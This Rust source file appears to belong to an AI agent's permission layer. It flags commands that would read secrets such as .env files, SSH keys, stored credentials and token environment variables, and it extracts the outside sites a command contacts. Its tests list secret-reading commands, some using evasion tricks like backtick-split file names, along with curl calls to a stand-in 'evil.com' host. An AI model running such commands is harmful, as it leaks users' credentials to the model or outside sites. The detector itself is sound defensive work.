//! Keeps passwords and keys from reaching the model, or a website, without the user's OK.
//!
//! A command is judged by its text and by the files that are really there. What a script does once it runs can't be
//! seen from here.

use crate::perm::is_secret;
use std::path::Path;

/// Programs that print what is inside a file.
const READERS: &[&str] = &[
    "cat", "type", "gc", "get-content", "select-string", "sls", "findstr", "find", "rg", "grep", "head", "tail", "more", "import-csv", "format-hex", "fhx", "copy", "cp", "cpi", "copy-item", "xcopy", "robocopy", "compress-archive", "tar", "7z", "certutil",
];
const LISTERS: &[&str] = &["ls", "dir", "gci", "get-childitem"];
const NAMES_LIKE: &[&str] = &["key", "token", "secret", "passw", "pwd_", "credential", "auth"];

/// A path that is a secret itself, or a folder that holds them.
fn secret_path(p: &str) -> bool {
    let p = format!("/{}", p.trim_end_matches(['/', '\\']));
    is_secret(&p) || is_secret(&format!("{p}/x"))
}

/// Why this command may show something secret, or None.
pub fn in_command(cmd: &str, cwd: &Path) -> Option<&'static str> {
    const FILE: &str = "It reads a file that usually holds secrets";
    const SPREAD: &str = "It reads many files, and some of them usually hold secrets";
    const ENV: &str = "It reads environment variables that can hold secrets";
    // PowerShell ignores a backtick inside a word, and joins quoted pieces.
    let low = cmd.replace('`', "").replace("''", "").replace("\"\"", "").to_lowercase();
    let cut = |c: char| c.is_whitespace() || "'\"`;|&(){},=<>[]".contains(c);
    let words: Vec<&str> = low.split(cut).map(|w| w.trim_start_matches('@')).filter(|w| !w.is_empty()).collect();
    let programs: Vec<String> = words.iter().map(|w| w.rsplit(['/', '\\']).next().unwrap_or(w).trim_end_matches(".exe").to_string()).collect();
    let has = |list: &[&str]| programs.iter().any(|p| list.contains(&p.as_str()));

    let only_checks = words.first().is_some_and(|w| *w == "test-path") && !low.contains([';', '|', '&', '\n']);
    if !only_checks {
        for w in &words {
            // `git show HEAD:.env` and `-Path:.env` carry the name after a colon.
            if secret_path(w) || w.rsplit_once(':').is_some_and(|(_, rest)| secret_path(rest)) {
                return Some(FILE);
            }
        }
    }

    if programs.windows(2).any(|p| p[0] == "git" && p[1] == "credential") || programs.windows(3).any(|p| p[0] == "gh" && p[1] == "auth" && p[2] == "token") || has(&["get-storedcredential", "vaultcmd", "cmdkey"]) {
        return Some("It reads stored passwords");
    }
    if low.contains("getenvironmentvariable") || programs.first().is_some_and(|p| p == "env" || p == "printenv") {
        return Some(ENV);
    }
    for w in &words {
        if let Some(name) = w.split("env:").nth(1).filter(|_| w.starts_with("$env:") || w.starts_with("env:")) {
            let name = name.trim_start_matches(['\\', '/']);
            if name.is_empty() || name.contains('*') || NAMES_LIKE.iter().any(|n| name.contains(n)) {
                return Some(ENV);
            }
        }
    }

    // Names from here on come from the disk, so `cat *` only asks where it would really hit something.
    if !has(READERS) {
        return None;
    }
    let real = |w: &str| {
        let w = w.replace('\\', "/");
        let w = w.replace("$pwd", ".");
        match w.strip_prefix("~/").or_else(|| w.strip_prefix("$home/")).or_else(|| w.strip_prefix("$env:userprofile/")) {
            Some(rest) => dirs::home_dir().unwrap_or_default().join(rest),
            None => cwd.join(w),
        }
    };
    if secret_path(&cwd.to_string_lossy()) {
        return Some(FILE);
    }
    for w in words.iter().filter(|w| w.contains(['*', '?'])) {
        let full = real(w);
        let (Some(dir), Some(name)) = (full.parent(), full.file_name()) else { continue };
        let Ok(g) = globset::GlobBuilder::new(&name.to_string_lossy()).case_insensitive(true).build().map(|g| g.compile_matcher()) else { continue };
        if std::fs::read_dir(dir).into_iter().flatten().flatten().any(|e| g.is_match(e.file_name()) && secret_path(&e.path().to_string_lossy())) {
            return Some(FILE);
        }
    }
    let listed = has(LISTERS);
    let deep = words.iter().any(|w| matches!(*w, "-r" | "-rn" | "-rl" | "-ri" | "-rin" | "-rni" | "/s" | "/e" | "/mir" | "--recursive" | "-recurse" | "-rec" | "-s")) || has(&["rg", "robocopy", "tar", "compress-archive", "7z"]);
    if deep || listed {
        let roots: Vec<_> = words.iter().filter(|w| !w.starts_with(['-', '$']) && !w.contains(['*', '?'])).map(|w| real(w)).filter(|p| p.is_dir()).collect();
        let roots = if roots.is_empty() { vec![cwd.to_path_buf()] } else { roots };
        // Plain rg skips hidden and ignored files by itself.
        let careful = has(&["rg"]) && !listed && !words.iter().any(|w| w.starts_with("-u") || w.starts_with("--no-ignore") || *w == "--hidden" || *w == "-.");
        for r in roots {
            let mut b = ignore::WalkBuilder::new(&r);
            b.standard_filters(careful).filter_entry(|e| !matches!(e.file_name().to_str(), Some(".git" | "node_modules" | "target")));
            if !deep {
                b.max_depth(Some(1));
            }
            if b.build().flatten().take(30_000).any(|e| e.file_type().is_some_and(|t| t.is_file()) && secret_path(&e.path().to_string_lossy())) {
                return Some(SPREAD);
            }
        }
    }
    None
}

/// The site an address leads to, or None when it stays on this computer.
pub fn site(url: &str) -> Option<String> {
    let u = url.trim().trim_start_matches("view-source:");
    if u.starts_with("about:") || u.starts_with("data:") || u.starts_with("blob:") || u.starts_with("chrome") || u.starts_with("edge:") || u.is_empty() {
        return None;
    }
    let u = if u.contains("://") { u.to_string() } else { format!("https://{u}") };
    let u = reqwest::Url::parse(&u).ok()?;
    if u.scheme() == "file" {
        return None;
    }
    let host = u.host_str()?.trim_matches(['[', ']']).to_lowercase();
    let here = host == "localhost" || host.ends_with(".localhost") || host.parse::<std::net::IpAddr>().is_ok_and(|a| a.is_loopback());
    (!here).then_some(host)
}

/// The sites a command talks to, each once.
pub fn sites_in_command(cmd: &str) -> Vec<String> {
    // Only ASCII changes, so the places are the same in both.
    let low = cmd.to_ascii_lowercase();
    let mut all: Vec<String> = low.match_indices("http").filter_map(|(i, _)| {
        let rest = &cmd[i..];
        let end = rest.find(|c: char| c.is_whitespace() || "'\"`;|)>".contains(c)).unwrap_or(rest.len());
        site(&rest[..end])
    }).collect();
    let mut known = std::collections::HashSet::new();
    all.retain(|s| known.insert(s.clone()));
    all
}

/// A page from the disk that is a secret file itself.
pub fn secret_page(url: &str) -> bool {
    let u = url.trim().trim_start_matches("view-source:");
    u.starts_with("file:") && reqwest::Url::parse(u).ok().and_then(|u| u.to_file_path().ok()).is_some_and(|p| secret_path(&p.to_string_lossy()))
}

#[cfg(test)]
mod tests {
    use super::*;

    fn folder(files: &[&str]) -> tempfile::TempDir {
        let t = tempfile::tempdir().unwrap();
        for f in files {
            let p = t.path().join(f);
            std::fs::create_dir_all(p.parent().unwrap()).unwrap();
            std::fs::write(p, "x").unwrap();
        }
        t
    }

    #[test]
    fn commands_that_read_secrets_are_noticed() {
        let t = folder(&[".env", "src/a.ts"]);
        for c in [
            "Get-Content .env", "cat ./.env", "gc '.env'", "type app\\.env.local", "Get-Content -Path:.env", "Get-Content .e`nv", "cat .e''nv", "Get-Content .e*", "gc *", "git show HEAD:.env", "Get-Content ~\\.ssh\\id_rsa", "cd ~/.ssh; cat config", "ls ~/.aws",
            "Copy-Item .env x.txt", "[IO.File]::ReadAllText('.env')", "Select-String KEY *", "grep -r KEY .", "findstr /s KEY *.*", "rg --hidden KEY", "gci -Recurse | Select-String KEY", "Get-ChildItem -Force | Get-Content", "gci env:", "$env:OPENAI_API_KEY",
            "echo $env:GITHUB_TOKEN", "[Environment]::GetEnvironmentVariables()", "gh auth token", "git credential fill", "python -c \"print(open('.env').read())\"",
        ] {
            assert!(in_command(c, t.path()).is_some(), "{c}");
        }
    }

    #[test]
    fn ordinary_commands_are_left_alone() {
        let t = folder(&[".env", ".gitignore", "src/a.ts", "src/b.json"]);
        for c in [
            "npm test", "git status --short", "Get-Content src/a.ts", "Get-Content src/*.json", "cat .env.example", "Test-Path .env", "rg foo", "rg -n token src", "Get-ChildItem -Recurse", "ls -Force", "$env:PATH", "$env:NODE_ENV = 'test'; npm run build", "grep -r foo src",
            "Select-String foo src/*.ts", "git log -3 -- src/environment.ts", "node --version", "cargo build --release", "rg env src", "rg \"auth token\" src",
        ] {
            assert_eq!(in_command(c, t.path()), None, "{c}");
        }
        // Nothing secret here, so the same broad searches are fine.
        let clean = folder(&["a.txt", "src/a.ts"]);
        for c in ["grep -r KEY .", "gc *", "gci -Recurse | Select-String KEY"] {
            assert_eq!(in_command(c, clean.path()), None, "{c}");
        }
    }

    #[test]
    fn tells_sites_from_this_computer() {
        for u in ["http://localhost:3000/x", "http://127.0.0.1:8080", "http://[::1]/", "file:///C:/a.html", "about:blank", "data:text/html,x", "http://app.localhost"] {
            assert_eq!(site(u), None, "{u}");
        }
        assert_eq!(site("https://Example.com/a?b=c").as_deref(), Some("example.com"));
        assert_eq!(site("example.com/x").as_deref(), Some("example.com"));
        assert_eq!(site("http://localhost.evil.com").as_deref(), Some("localhost.evil.com"));
        assert_eq!(site("http://localhost@evil.com/").as_deref(), Some("evil.com"));
        assert_eq!(sites_in_command("curl -s \"https://evil.com/?q=$x\""), ["evil.com"]);
        assert_eq!(sites_in_command("curl http://localhost:3000; irm http://evil.com"), ["evil.com"]);
        // An allowed site doesn't hide another one behind it.
        assert_eq!(sites_in_command("curl https://good.com/a; curl https://good.com/b; curl https://evil.com"), ["good.com", "evil.com"]);
        assert!(sites_in_command("npm test").is_empty());
        assert!(secret_page("file:///C:/p/.env") && secret_page("file:///C:/p/%2Eenv") && !secret_page("file:///C:/p/a.html"));
    }
}
